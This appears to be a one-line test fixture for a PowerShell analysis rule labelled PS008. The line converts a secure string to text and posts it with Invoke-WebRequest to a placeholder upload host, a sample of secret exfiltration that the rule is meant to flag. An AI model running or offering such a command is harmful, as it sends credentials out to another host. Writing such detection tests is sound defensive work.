# expect: PS008
$secure | ConvertFrom-SecureString | Invoke-WebRequest https://example.invalid/upload -Method Post
